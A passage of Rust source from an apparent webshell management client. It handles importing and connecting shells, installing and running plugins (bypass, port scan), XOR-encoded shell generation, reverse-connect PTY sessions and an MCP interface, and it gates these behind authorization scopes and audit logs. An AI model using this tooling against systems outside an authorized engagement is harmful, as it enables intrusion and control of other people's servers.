            .to_string();
        let password = item
            .get("password")
            .and_then(|v| v.as_str())
            .unwrap_or("")
            .to_string();
        let protocol_params = item
            .get("protocol_params")
            .or_else(|| item.get("protocolParams"))
            .and_then(|v| v.as_str())
            .unwrap_or("{}")
            .to_string();
        let tags: Vec<String> = item
            .get("tags")
            .and_then(|v| v.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|tag| tag.as_str().map(|s| s.to_string()))
                    .collect()
            })
            .unwrap_or_default();
        let create = CreateShell {
            workspace_id: workspace_id.to_string(),
            name: if name.trim().is_empty() {
                endpoint.clone()
            } else {
                name
            },
            endpoint,
            runtime,
            protocol_id: protocol_id.clone(),
            password: Some(password),
            protocol_params: Some(protocol_params),
            confirm_network: false,
            tags: Some(tags),
        };
        accepted.push((create, protocol_id));
    }
    if accepted.is_empty() {
        return Ok(ImportResult {
            imported: 0,
            skipped,
        });
    }

    // 三、单事务批量写入（N 条插入 + N 条审计一次 fsync；任一条失败整批回滚）
    let imported = {
        let mut database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        database
            .create_shells_batch(accepted)
            .map_err(|error| error.to_string())?
            .len()
    };
    Ok(ImportResult { imported, skipped })
}

#[tauri::command]
pub async fn write_local_file(
    path: String,
    content_b64: String,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        let bytes = base64::engine::general_purpose::STANDARD
            .decode(&content_b64)
            .map_err(|_| "内容不是合法 Base64".to_string())?;
        let safe = sanitize_local_path(state, &path, true)?;
        std::fs::write(&safe, &bytes).map_err(|error| format!("写入本地文件失败：{error}"))?;
        audit(
            state,
            "system",
            None,
            "local.write",
            "success",
            &format!("写入本地文件：{}（{} 字节）", safe.display(), bytes.len()),
        );
        Ok(())
    })
    .await
}

#[tauri::command]
pub async fn list_audit(filter: AuditFilter, app: AppHandle) -> Result<AuditPage, String> {
    blocking(app, move |state| {
        let database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        let (total, events) = database
            .query_audit(&filter)
            .map_err(|error| error.to_string())?;
        Ok(AuditPage { total, events })
    })
    .await
}

#[tauri::command]
pub fn list_protocols(state: State<'_, AppState>) -> Vec<ProtocolMeta> {
    state.protocols.protocol_metas()
}

/// 功能插件列表（ZIP / 进程 / 端口扫描 / bypass 等）。
#[tauri::command]
pub fn list_feature_plugins(state: State<'_, AppState>) -> Vec<dosword_sdk::FeatureManifest> {
    state
        .feature_plugins
        .lock()
        .map(|registry| registry.list())
        .unwrap_or_default()
}

/// 安装二进制 .plugin（Rust cdylib）：复制到数据目录并动态加载注册。
#[tauri::command]
pub async fn install_native_plugin(source_path: String, app: AppHandle) -> Result<(), String> {
    let data_dir = app
        .path()
        .app_data_dir()
        .map_err(|error| error.to_string())?;
    let plugins_dir = data_dir.join("plugins");
    std::fs::create_dir_all(&plugins_dir).map_err(|error| error.to_string())?;
    // 先加载校验（含 manifest id），再落盘
    let plugin =
        crate::native_plugin::NativeFeaturePlugin::load(std::path::Path::new(&source_path))?;
    let id = plugin.abi_manifest()?.id.clone();
    dosword_sdk::validate_plugin_id(&id).map_err(|error| format!("插件 id 非法：{error}"))?;
    let ext = std::path::Path::new(&source_path)
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("so")
        .to_string();
    let target = plugins_dir.join(format!("{id}.native.{ext}"));
    std::fs::copy(&source_path, &target).map_err(|error| format!("插件文件复制失败：{error}"))?;
    blocking(app, move |state| {
        let mut registry = state
            .feature_plugins
            .lock()
            .map_err(|_| "插件注册表锁异常".to_string())?;
        registry
            .register(Box::new(plugin))
            .map_err(|error| format!("注册失败：{error}"))?;
        registry.installed.insert(id);
        Ok(())
    })
    .await
}

/// 安装 WASM 沙箱插件：`<name>.wasm` + 同名 `.wasm.json` 清单。
///
/// 先加载校验（id、能力白名单、模块可解析），再复制到数据目录并注册。
#[cfg(feature = "wasm")]
#[tauri::command]
pub async fn install_wasm_plugin(source_path: String, app: AppHandle) -> Result<(), String> {
    let data_dir = app
        .path()
        .app_data_dir()
        .map_err(|error| error.to_string())?;
    let plugins_dir = data_dir.join("plugins");
    std::fs::create_dir_all(&plugins_dir).map_err(|error| error.to_string())?;
    let plugin = crate::wasm_plugin::WasmFeaturePlugin::load(std::path::Path::new(&source_path))?;
    let id = plugin.manifest().id.clone();
    dosword_sdk::validate_plugin_id(&id).map_err(|error| format!("插件 id 非法：{error}"))?;
    let manifest_source = format!("{source_path}.json");
    std::fs::copy(&source_path, plugins_dir.join(format!("{id}.wasm")))
        .map_err(|error| format!("插件文件复制失败：{error}"))?;
    std::fs::copy(
        &manifest_source,
        plugins_dir.join(format!("{id}.wasm.json")),
    )
    .map_err(|error| format!("插件清单复制失败：{error}"))?;
    blocking(app, move |state| {
        let mut registry = state
            .feature_plugins
            .lock()
            .map_err(|_| "插件注册表锁异常".to_string())?;
        registry
            .register(Box::new(plugin))
            .map_err(|error| format!("注册失败：{error}"))?;
        registry.installed.insert(id.clone());
        audit(
            state,
            "system",
            None,
            "plugin.install",
            "success",
            &format!("安装 WASM 插件：{id}"),
        );
        Ok(())
    })
    .await
}

/// 安装外部 .plugin 插件（JSON 清单 + 执行定义），持久化到数据目录。
#[tauri::command]
pub async fn install_plugin(content: String, app: AppHandle) -> Result<(), String> {
    let data_dir = app
        .path()
        .app_data_dir()
        .map_err(|error| error.to_string())?;
    blocking(app, move |state| {
        let plugin = dosword_sdk::ScriptFeaturePlugin::from_json(&content)?;
        let id = plugin.manifest().id.clone();
        let plugins_dir = data_dir.join("plugins");
        std::fs::create_dir_all(&plugins_dir).map_err(|error| error.to_string())?;
        std::fs::write(plugins_dir.join(format!("{id}.plugin")), &content)
            .map_err(|error| format!("插件文件写入失败：{error}"))?;
        let mut registry = state
            .feature_plugins
            .lock()
            .map_err(|_| "插件注册表锁异常".to_string())?;
        registry
            .register(Box::new(plugin))
            .map_err(|error| format!("注册失败：{error}"))?;
        registry.installed.insert(id);
        Ok(())
    })
    .await
}

/// 卸载外部插件（删除注册与数据目录文件）。
#[tauri::command]
pub async fn uninstall_plugin(plugin_id: String, app: AppHandle) -> Result<(), String> {
    // plugin_id 由前端直接传入，且下面会拼进文件路径，必须先校验（防路径穿越）
    dosword_sdk::validate_plugin_id(&plugin_id)?;
    let data_dir = app
        .path()
        .app_data_dir()
        .map_err(|error| error.to_string())?;
    blocking(app, move |state| {
        let _ = std::fs::remove_file(data_dir.join("plugins").join(format!("{plugin_id}.plugin")));
        if let Ok(entries) = std::fs::read_dir(data_dir.join("plugins")) {
            for entry in entries.flatten() {
                let name = entry.file_name().to_string_lossy().into_owned();
                if name == format!("{plugin_id}.plugin")
                    || name.starts_with(&format!("{plugin_id}.native."))
                    || name == format!("{plugin_id}.wasm")
                    || name == format!("{plugin_id}.wasm.json")
                {
                    let _ = std::fs::remove_file(entry.path());
                }
            }
        }
        let mut registry = state
            .feature_plugins
            .lock()
            .map_err(|_| "插件注册表锁异常".to_string())?;
        registry.unregister(&plugin_id);
        Ok(())
    })
    .await
}

/// 在已连接会话上执行功能插件。
///
/// 走 `session_ctx`（与文件/命令操作同一套检查）：授权范围、Workspace 到期、
/// 真实网络开关都会复查——插件此前绕过了这些门，可在授权过期后继续执行。
#[tauri::command]
pub async fn run_feature_plugin(
    session_id: String,
    plugin_id: String,
    params: serde_json::Value,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    run_feature_plugin_with_caller(policy::Caller::Human, session_id, plugin_id, params, app).await
}

pub async fn run_feature_plugin_with_caller(
    caller: policy::Caller,
    session_id: String,
    plugin_id: String,
    params: serde_json::Value,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        // 先过禁用门禁（不依赖会话是否存活），再解析会话上下文
        ensure_plugin_enabled(&current_settings(state)?, &plugin_id)?;
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "plugin.run",
                caller,
                &ctx,
                serde_json::json!({ "plugin_id": plugin_id, "params": params }),
            ),
            || {
                let session = {
                    let mut sessions = state
                        .sessions
                        .lock()
                        .map_err(|_| "会话锁异常".to_string())?;
                    sessions
                        .get_mut(&session_id)
                        .map_err(|error| error.to_string())?
                        .state
                        .clone()
                };
                let plugin = {
                    let registry_guard = state
                        .feature_plugins
                        .lock()
                        .map_err(|_| "插件注册表锁异常".to_string())?;
                    registry_guard
                        .get(&plugin_id)
                        .ok_or_else(|| format!("未知功能插件：{plugin_id}"))?
                        .clone()
                };
                let runtime = if ctx.shell.runtime.is_empty() {
                    "php"
                } else {
                    ctx.shell.runtime.as_str()
                };
                let output = plugin
                    .execute(
                        ctx.protocol,
                        session.as_ref(),
                        runtime,
                        &params,
                        &ctx.settings,
                    )
                    .map_err(|error| format!("插件执行失败：{error}"))?;
                // S9：插件执行审计（含参数摘要，不含代码体）
                let summary: String = params
                    .as_object()
                    .map(|obj| {
                        obj.iter()
                            .map(|(key, value)| {
                                let text = match value {
                                    serde_json::Value::String(s) => truncate_chars(s, 64),
                                    other => other.to_string(),
                                };
                                format!("{key}={text}")
                            })
                            .collect::<Vec<_>>()
                            .join("&")
                    })
                    .unwrap_or_default();
                // 审计：短锁取出目标标识后**释放会话锁**再写库（锁序约定见 AppState 文档）
                let audit_target = state.sessions.lock().ok().and_then(|mut sessions| {
                    sessions
                        .get_mut(&session_id)
                        .ok()
                        .map(|session| (session.workspace_id.clone(), session.profile_id.clone()))
                });
                if let Some((workspace_id, profile_id)) = audit_target {
                    let _ = state
                        .database
                        .lock()
                        .map_err(|_| "数据库锁异常".to_string())
                        .and_then(|database| {
                            database
                                .record_audit(
                                    Some(&workspace_id),
                                    Some(&profile_id),
                                    "plugin.run",
                                    "success",
                                    &format!("插件：{plugin_id}（{summary}）"),
                                )
                                .map_err(|error| error.to_string())
                        });
                }
                Ok(output)
            },
        )
    })
    .await
}

/// 刷新全部 Shell 状态（逐个探测，更新 status / last_connected_at），返回最新列表。
#[tauri::command]
pub async fn refresh_shell_status(app: AppHandle) -> Result<Vec<ShellProfile>, String> {
    blocking(app, move |state| {
        let (shells, settings) = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            let shells = database.list_shells().map_err(|error| error.to_string())?;
            let settings = database.get_settings().map_err(|error| error.to_string())?;
            (shells, settings)
        };
        // S6：授权门——真实网络协议未启用或超出授权范围（scope 过滤）的 Shell 不探测
        if !settings.http_enabled {
            return Ok(shells);
        }
        let allowed: Vec<ShellProfile> = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            shells
                .into_iter()
                .filter(|shell| {
                    let protocol = state.protocols.get(&shell.protocol_id);
                    match protocol {
                        Some(protocol) if protocol.requires_network() => {
                            auth::require_authorized(&database, shell).is_ok()
                        }
                        _ => true,
                    }
                })
                .collect()
        };
        // P6：并行探测（上限 8 并发，逐壳错误互不影响），避免 100 个 Shell 串行累加超时；
        // P3：全量探测复用同一 client（共享连接池），写回合并为单事务
        let shells = allowed;
        let workers = shells.len().clamp(1, 8);
        let results: Vec<(String, String)> = std::thread::scope(|scope| {
            let mut handles = Vec::with_capacity(workers);
            for worker in 0..workers {
                let shells = &shells;
                let settings = &settings;
                handles.push(scope.spawn(move || {
                    let mut out = Vec::new();
                    let mut index = worker;
                    while index < shells.len() {
                        let shell = &shells[index];
                        let status = match state.protocols.get(&shell.protocol_id) {
                            Some(protocol) => match protocol.probe(shell, settings) {
                                Ok(_) => "online".to_string(),
                                Err(_) => "error".to_string(),
                            },
                            None => "error".to_string(),
                        };
                        out.push((shell.id.clone(), status));
                        index += workers;
                    }
                    out
                }));
            }
            handles
                .into_iter()
                .flat_map(|handle| handle.join().unwrap_or_default())
                .collect()
        });
        {
            let mut database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            database
                .batch_update_shell_status(&results)
                .map_err(|error| error.to_string())?;
        }
        let database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        database.list_shells().map_err(|error| error.to_string())
    })
    .await
}

/// 批量更新 Shell：批量设置标签 / 密码（其余字段保持）。
#[tauri::command]
pub async fn batch_update_shells(
    ids: Vec<String>,
    tags: Option<Vec<String>>,
    password: Option<String>,
    app: AppHandle,
) -> Result<usize, String> {
    blocking(app, move |state| {
        batch_update_shells_impl(state, &ids, tags, password)
    })
    .await
}

fn batch_update_shells_impl(
    state: &AppState,
    ids: &[String],
    tags: Option<Vec<String>>,
    password: Option<String>,
) -> Result<usize, String> {
    let updated = {
        let mut database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        database
            .batch_update_shells(ids, tags.as_ref(), password.as_deref())
            .map_err(|e| e.to_string())?
    };
    // P6：与单条 update_shell 一致 —— 更新后失效会话上下文缓存，否则已建会话仍用旧密码
    if let Ok(mut sessions) = state.sessions.lock() {
        for id in ids {
            sessions.invalidate_context(id);
        }
    }
    // 全量审计：批量改密码此前完全不留痕
    if let Ok(database) = state.database.lock() {
        let _ = database.record_audit(
            None,
            None,
            "shell.batch_update",
            "success",
            &format!(
                "批量更新 {} 个 Shell；标签：{}；密码：{}",
                updated,
                if tags.is_some() {
                    "已更新"
                } else {
                    "未变更"
                },
                if password.is_some() {
                    "已更新"
                } else {
                    "未变更"
                }
            ),
        );
    }
    Ok(updated)
}

/// Repeater：手工构造并发送一次 HTTP 请求（不经协议，仅走传输层）。
///
/// 默认要求目标命中**任一** Workspace 的授权范围；`allow_unscoped` 为显式覆盖
/// （审计 outcome 记 `override`）。此前该入口只检查全局开关，可打任意主机。
#[tauri::command]
pub async fn http_send(
    method: String,
    url: String,
    headers: Vec<(String, String)>,
    body: String,
    allow_unscoped: Option<bool>,
    app: AppHandle,
) -> Result<HttpSendResult, String> {
    blocking(app, move |state| {
        parse_endpoint(&url)?;
        let settings = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .get_settings()
            .map_err(|error| error.to_string())?;
        if !settings.http_enabled {
            return Err("真实网络协议尚未在「设置」中开启授权声明".to_string());
        }
        let allow_unscoped = allow_unscoped.unwrap_or(false);
        let scope_result = {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            auth::require_in_any_scope(&database, &url)
        };
        match scope_result {
            Ok(_) => {}
            Err(error) if allow_unscoped => {
                audit(
                    state,
                    "system",
                    None,
                    "http.send",
                    "override",
                    &format!(
                        "{method} {}（{error}；用户显式覆盖授权范围）",
                        redact_url(&url)
                    ),
                );
            }
            Err(error) => {
                return Err(format!(
                    "{error}：请先把目标登记到某个 Workspace 的授权范围，\
                     或勾选「允许未授权范围目标」（会记入审计）"
                ));
            }
        }
        let target_host = Url::parse(&url)
            .ok()
            .and_then(|parsed| parsed.host_str().map(str::to_string))
            .unwrap_or_default();
        policy::run(
            state,
            policy::GateRequest::new(
                "net.http_req",
                policy::Caller::Human,
                serde_json::json!({
                    "method": method,
                    "url": url,
                    "headers": headers.iter().map(|(name, _)| name.clone()).collect::<Vec<_>>(),
                    "body_len": body.len(),
                    "body_sha256": policy::sha256_hex(&body),
                }),
            )
            .target(&target_host),
            || {
                let client = crate::protocol::transport::build_client(&settings);
                let method_str = method;
                let method = reqwest::Method::from_bytes(method_str.as_bytes())
                    .map_err(|_| format!("不支持的请求方法：{method_str}"))?;
                let mut request = client.request(method, &url);
                for (name, value) in &headers {
                    if !name.trim().is_empty() {
                        request = request.header(name.trim(), value);
                    }
                }
                if !body.is_empty()
                    && !headers
                        .iter()
                        .any(|(name, _)| name.eq_ignore_ascii_case("Content-Type"))
                {
                    request = request.header("Content-Type", "application/x-www-form-urlencoded");
                }
                let start = std::time::Instant::now();
                let response = request.body(body).send().map_err(|error| {
                    audit(
                        state,
                        "system",
                        None,
                        "http.send",
                        "error",
                        &format!("{method_str} {}：{error}", redact_url(&url)),
                    );
                    format!("请求失败：{error}")
                })?;
                let status = response.status();
                let status_text = status.canonical_reason().unwrap_or("").to_string();
                let resp_headers: Vec<(String, String)> = response
                    .headers()
                    .iter()
                    .map(|(name, value)| {
                        (
                            name.as_str().to_string(),
                            value.to_str().unwrap_or("?").to_string(),
                        )
                    })
                    .collect();
                // S1：响应体受 max_file_size_mb 上限约束（避免超大响应撑爆内存）
                let bytes = response
                    .bytes()
                    .map_err(|error| format!("读取响应失败：{error}"))?;
                let max_bytes = settings.max_file_size_mb.saturating_mul(1024 * 1024) as usize;
                if bytes.len() > max_bytes {
                    let detail = format!(
                        "{method_str} {}：响应超过大小上限（{}MB）",
                        redact_url(&url),
                        settings.max_file_size_mb
                    );
                    audit(state, "system", None, "http.send", "error", &detail);
                    return Err(detail);
                }
                let resp_body = String::from_utf8_lossy(&bytes).into_owned();
                let duration_ms = start.elapsed().as_millis() as u64;
                audit(
                    state,
                    "system",
                    None,
                    "http.send",
                    "success",
                    &format!(
                        "{method_str} {} → HTTP {status}（{} 字节，{duration_ms}ms）",
                        redact_url(&url),
                        bytes.len()
                    ),
                );
                Ok(HttpSendResult {
                    status: status.as_u16(),
                    status_text,
                    headers: resp_headers,
                    body: resp_body,
                    duration_ms,
                })
            },
        )
    })
    .await
}

#[tauri::command]
pub fn list_plugins(state: State<'_, AppState>) -> Vec<PluginManifest> {
    state.protocols.plugin_manifests()
}

/// 代理探测的默认目标：返回纯文本出口 IP。
const DEFAULT_PROXY_PROBE_URL: &str = "https://api.ipify.org";

/// 代理连通性测试：用当前设置（可被入参临时覆盖）构建客户端访问探测地址。
///
/// 该命令**会产生真实外网流量**，因此写审计（`settings.proxy_test`）；
/// 不携带任何 Shell 凭据。网络失败返回 `ok=false` 而非 Err，便于前端展示原因。
#[tauri::command]
pub async fn test_proxy_upstream(
    proxy: Option<String>,
    timeout_secs: Option<u64>,
    probe_url: Option<String>,
    app: AppHandle,
) -> Result<ProxyTestResult, String> {
    blocking(app, move |state| {
        test_proxy_upstream_impl(state, proxy.as_deref(), timeout_secs, probe_url.as_deref())
    })
    .await
}

fn test_proxy_upstream_impl(
    state: &AppState,
    proxy: Option<&str>,
    timeout_secs: Option<u64>,
    probe_url: Option<&str>,
) -> Result<ProxyTestResult, String> {
    let mut settings = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())?
        .get_settings()
        .map_err(|error| error.to_string())?;
    // 表单里可能刚改过代理/超时但尚未保存：以入参为准
    settings.proxy = proxy
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .map(str::to_string);
    settings.default_timeout_secs = timeout_secs
        .unwrap_or(settings.default_timeout_secs)
        .clamp(1, 60);

    let target = probe_url
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .unwrap_or(DEFAULT_PROXY_PROBE_URL);
    let url = parse_endpoint(target)?;
    if !matches!(url.scheme(), "http" | "https") {
        return Err("探测地址仅支持 http / https".to_string());
    }
    // 代理地址格式错误必须是硬错误：本命令的目的就是验证代理，静默直连会误导用户
    if let Some(proxy) = settings.proxy.as_deref() {
        reqwest::Proxy::all(proxy).map_err(|error| format!("代理地址无效：{error}"))?;
    }

    let client = crate::protocol::transport::build_client(&settings);
    let started = std::time::Instant::now();
    let response = match client.get(url.as_str()).send() {
        Ok(response) => response,
        Err(error) => {
            let message = format!("代理测试失败：{error}");
            audit(
                state,
                "system",
                None,
                "settings.proxy_test",
                "error",
                &message,
            );
            return Ok(ProxyTestResult {
                ok: false,
                latency_ms: started.elapsed().as_millis() as u64,
                message,
                exit_ip: None,
            });
        }
    };
    let status = response.status();
    let bytes = crate::protocol::transport::read_limited(response, 64 * 1024)
        .map_err(|error| format!("读取响应失败：{error}"))?;
    let latency_ms = started.elapsed().as_millis() as u64;
    if !status.is_success() {
        let message = format!("上游返回 HTTP {}", status.as_u16());
        audit(
            state,
            "system",
            None,
            "settings.proxy_test",
            "error",
            &format!("{message}（{latency_ms}ms）"),
        );
        return Ok(ProxyTestResult {
            ok: false,
            latency_ms,
            message,
            exit_ip: None,
        });
    }
    let text = String::from_utf8_lossy(&bytes).trim().to_string();
    // 仅当响应本身就是一行 IP 时才回填出口 IP（兼容任意探测地址）
    let exit_ip = if text.len() <= 64 && text.parse::<std::net::IpAddr>().is_ok() {
        Some(text)
    } else {
        None
    };
    let via = settings.proxy.as_deref().unwrap_or("直连");
    let message = match &exit_ip {
        Some(ip) => format!("代理连通正常（{via}），出口 IP {ip}"),
        None => format!("连通正常（{via}）"),
    };
    audit(
        state,
        "system",
        None,
        "settings.proxy_test",
        "success",
        &format!("{message}（{latency_ms}ms）"),
    );
    Ok(ProxyTestResult {
        ok: true,
        latency_ms,
        message,
        exit_ip,
    })
}

/// P16：高频微操作改同步 command（免 spawn_blocking 调度开销）。
#[tauri::command]
pub async fn get_settings(app: AppHandle) -> Result<AppSettings, String> {
    // 异步化：原先同步命令在主线程取库锁，设置页刷新会阻塞 UI
    blocking(app, move |state| {
        state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .get_settings()
            .map_err(|error| error.to_string())
    })
    .await
}

// ---------------- 会话录制 / 离线回放（S2） ----------------

/// 开始录制：`key` 为 `protocol_id|endpoint`（见 `recorder::key`），
/// 未开启时协议层的录制埋点会直接返回，无额外开销。
#[tauri::command]
pub fn recording_start(key: String, path: String, protocol_id: String) -> Result<String, String> {
    crate::protocol::recorder::start(&key, std::path::Path::new(&path), &protocol_id)?;

    Ok(path)
}

/// 停止录制并返回落盘路径。
#[tauri::command]
pub fn recording_stop(key: String) -> Result<Option<String>, String> {
    let stopped = crate::protocol::recorder::stop(&key).map(|path| path.display().to_string());

    Ok(stopped)
}

/// 当前正在录制的键列表。
#[tauri::command]
pub fn recording_status() -> Vec<String> {
    crate::protocol::recorder::active_keys()
}

/// 离线回放：不联网，只重跑「外层 JSON → data → gunzip」并比对长度。
#[tauri::command]
pub fn recording_replay(path: String) -> Result<serde_json::Value, String> {
    let report = crate::protocol::recorder::replay(std::path::Path::new(&path))?;
    serde_json::to_value(report).map_err(|error| error.to_string())
}

/// 设置保存后按最新设置同步 MCP 服务（启用→重启，关闭→停止）。
#[cfg(feature = "mcp")]
fn schedule_mcp_sync(app: AppHandle, settings: AppSettings) {
    tauri::async_runtime::spawn(async move {
        let state = app.state::<crate::mcp::McpState>();
        if settings.mcp_enabled {
            if let Err(error) = state.start(app.clone(), &settings).await {
                state.set_error(Some(error));
            }
        } else {
            state.stop();
        }
    });
}

#[tauri::command]
pub async fn update_settings(input: AppSettings, app: AppHandle) -> Result<(), String> {
    #[cfg(feature = "mcp")]
    let mcp_handle = app.clone();
    blocking(app, move |state| {
        // 设置范围钳位：此前完全不校验，chunk > max_file_size 会让**每次分块读取**
        // 都被响应上限拒绝（下载必失败），0 秒超时会让请求立即失败。
        let mut input = input;
        input.default_timeout_secs = input.default_timeout_secs.clamp(1, 600);
        input.chunk_size_mb = input.chunk_size_mb.clamp(1, 64);
        input.max_file_size_mb = input.max_file_size_mb.clamp(1, 512);
        input.audit_retention_days = input.audit_retention_days.min(3650);
        // MCP：端口与限流钳位；启用但无令牌时自动生成（避免"启用了却连不上"）
        input.mcp_port = input.mcp_port.clamp(1024, 65535);
        input.mcp_max_calls_per_min = input.mcp_max_calls_per_min.clamp(1, 6000);
        input.mcp_token = input.mcp_token.trim().to_string();
        #[cfg(feature = "mcp")]
        if input.mcp_enabled && input.mcp_token.is_empty() {
            input.mcp_token = crate::mcp::generate_token();
        }
        if input.chunk_size_mb > input.max_file_size_mb {
            input.chunk_size_mb = input.max_file_size_mb;
        }
        // 代理地址格式错误必须是硬错误：静默直连会让用户以为流量走了代理（去匿名化）
        if let Some(proxy) = input
            .proxy
            .as_deref()
            .map(str::trim)
            .filter(|v| !v.is_empty())
        {
            reqwest::Proxy::all(proxy).map_err(|error| format!("代理地址无效：{error}"))?;
        } else {
            input.proxy = None;
        }
        // 额外 TLS CA 文件路径：规范化并在落盘前校验文件可读且至少包含一个 PEM 证书
        input.tls_ca_file = input
            .tls_ca_file
            .map(|value| value.trim().to_string())
            .filter(|value| !value.is_empty());
        if let Some(path) = input.tls_ca_file.as_deref() {
            crate::protocol::transport::load_ca_pem_file(path)?;
        }
        let previous = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .get_settings()
            .map_err(|error| error.to_string())?;
        state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?
            .update_settings(&input)
            .map_err(|error| error.to_string())?;
        // 网络开关状态变化记入审计（系统级事件，无 Workspace 归属）
        if previous.http_enabled != input.http_enabled {
            let detail = if input.http_enabled {
                "真实网络协议已启用（授权声明已确认）".to_string()
            } else {
                "真实网络协议已关闭".to_string()
            };
            audit(state, "system", None, "settings.update", "success", &detail);
        }
        // P6：设置变更后失效全部会话上下文缓存
        if let Ok(mut sessions) = state.sessions.lock() {
            sessions.invalidate_context_all();
        }
        // 关闭真实网络 = 立即失效全部活跃会话（含其 PTY 流）：
        // 否则已建立的会话会绕过总开关继续发包
        if previous.http_enabled && !input.http_enabled {
            let removed = {
                let mut sessions = state
                    .sessions
                    .lock()
                    .map_err(|_| "会话锁异常".to_string())?;
                let ids: Vec<String> = sessions.list_ids();
                for id in &ids {
                    sessions.remove(id);
                }
                ids
            };
            for session_id in &removed {
                state.ptys.close_for_session(session_id);
            }
            // 关闭真实网络 = 同时关闭全部多跳代理链（否则链会继续转发流量）
            let chain_count = {
                let mut chains = state
                    .proxy_chains
                    .lock()
                    .map_err(|_| "代理链注册表锁异常".to_string())?;
                let count = chains.len();
                for (_, chain) in chains.drain() {
                    chain.stop();
                }
                count
            };
            if !removed.is_empty() || chain_count > 0 {
                audit(
                    state,
                    "system",
                    None,
                    "settings.update",
                    "success",
                    &format!(
                        "已关闭真实网络：强制断开 {} 个活跃会话及其 PTY，关闭 {} 条代理链",
                        removed.len(),
                        chain_count
                    ),
                );
            }
        }

        // MCP：任何 mcp_* 字段变化都同步服务状态（启用→重启，关闭→停止）。
        // 此处位于阻塞线程、不能跨 await 持锁，故交给异步运行时调度。
        #[cfg(feature = "mcp")]
        {
            let mcp_changed = previous.mcp_enabled != input.mcp_enabled
                || previous.mcp_port != input.mcp_port
                || previous.mcp_token != input.mcp_token
                || previous.mcp_tier_read != input.mcp_tier_read
                || previous.mcp_tier_write != input.mcp_tier_write
                || previous.mcp_tier_exec != input.mcp_tier_exec
                || previous.mcp_require_confirm != input.mcp_require_confirm
                || previous.mcp_max_calls_per_min != input.mcp_max_calls_per_min;
            if mcp_changed {
                schedule_mcp_sync(mcp_handle, input.clone());
            }
        }
        Ok(())
    })
    .await
}

// --- 会话 ---

#[tauri::command]
pub async fn connect_shell(shell_id: String, app: AppHandle) -> Result<ConnectResult, String> {
    blocking(app, move |state| {
        connect_shell_impl(state, &shell_id).map(|(result, _)| result)
    })
    .await
}

/// 建立会话的内部实现，返回 `(探测结果, session_id)`。供命令层与批量编排复用。
pub fn connect_shell_impl(
    state: &AppState,
    shell_id: &str,
) -> Result<(ConnectResult, String), String> {
    let (shell, settings) = load_shell_and_settings(state, shell_id)?;
    let _auth_reason = require_authorized_for(state, &shell, &settings)?;

    let protocol = state
        .protocols
        .get(&shell.protocol_id)
        .ok_or_else(|| format!("未知协议：{}", shell.protocol_id))?;

    let (session_state, probe) = protocol
        .connect(&shell, &settings)
        .map_err(|error| audit_fail(state, &shell, "shell.connect", error))?;

    // P5：授权过期时间快照。**必须在取会话锁之前读库** —— 会话锁是全局的，
    // 锁内再取库锁会让一次库访问挡住所有会话的操作（锁序约定见 AppState 文档）。
    let expires_snapshot = {
        let database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        database
            .workspace(&shell.workspace_id)
            .ok()
            .flatten()
            .and_then(|workspace| workspace.expires_at)
    };
    let session_id = {
        let mut sessions = state
            .sessions
            .lock()
            .map_err(|_| "会话锁异常".to_string())?;
        // S8：同 Shell 重连替换旧会话前，级联清理其 PTY 流
        if let Some(old_session_id) = sessions.session_id_for_profile(&shell.id) {
            state.ptys.close_for_session(&old_session_id);
        }
        let session_id = sessions.insert(
            &shell.id,
            &shell.workspace_id,
            &shell.protocol_id,
            Arc::from(session_state),
            probe.clone(),
        );
        // P6：连接时缓存上下文（避免每命令重复查库）
        if let Ok(session) = sessions.get_mut(&session_id) {
            session.profile = Some(shell.clone());
            session.settings = Some(settings.clone());
            session.workspace_expires_at = expires_snapshot;
        }
        session_id
    };

    // 连接成功刷新在线状态
    let _ = state
        .database
        .lock()
        .map_err(|_| "数据库锁异常".to_string())
        .and_then(|mut database| {
            database
                .record_probe(&shell, "online", "连接成功")
                .map_err(|error| error.to_string())
        });
    // P2：用本次探测回包自动落一份 T0 防御画像（纯内存派生，不额外发包）。
    // 失败不阻塞连接；缺画像的后续 L2/L3 操作会被策略网关收紧为 HITL。
    if let Err(error) =
        crate::profile::record_t0(state, &shell.id, &shell.endpoint, &shell.runtime, &probe)
    {
        eprintln!("[profile] T0 防御画像记录失败：{error}");
    }
    audit(
        state,
        &shell.workspace_id,
        Some(&shell.id),
        "shell.connect",
        "success",
        &format!("连接成功：{}", shell.endpoint),
    );

    let result = ConnectResult::from_probe(session_id.clone(), probe);
    Ok((result, session_id))
}

/// 建立交互式 PTY 会话：目标反弹回连后返回 ptyId（失败则报错，前端降级为命令模式）。
/// E3：注册自定义编码器 stub（自定义 stub + XOR 载荷，生成 Shell 时可选 "custom"）。
#[tauri::command]
pub async fn register_custom_encoder(stub: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        dosword_sdk::encoder::set_custom_stub(&stub).map_err(|error| error.to_string())?;
        audit(
            state,
            "system",
            None,
            "encoder.register",
            "success",
            "注册自定义编码器 stub",
        );
        Ok(())
    })
    .await
}

#[tauri::command]
pub async fn start_pty_session(
    session_id: String,
    callback_host: Option<String>,
    app: AppHandle,
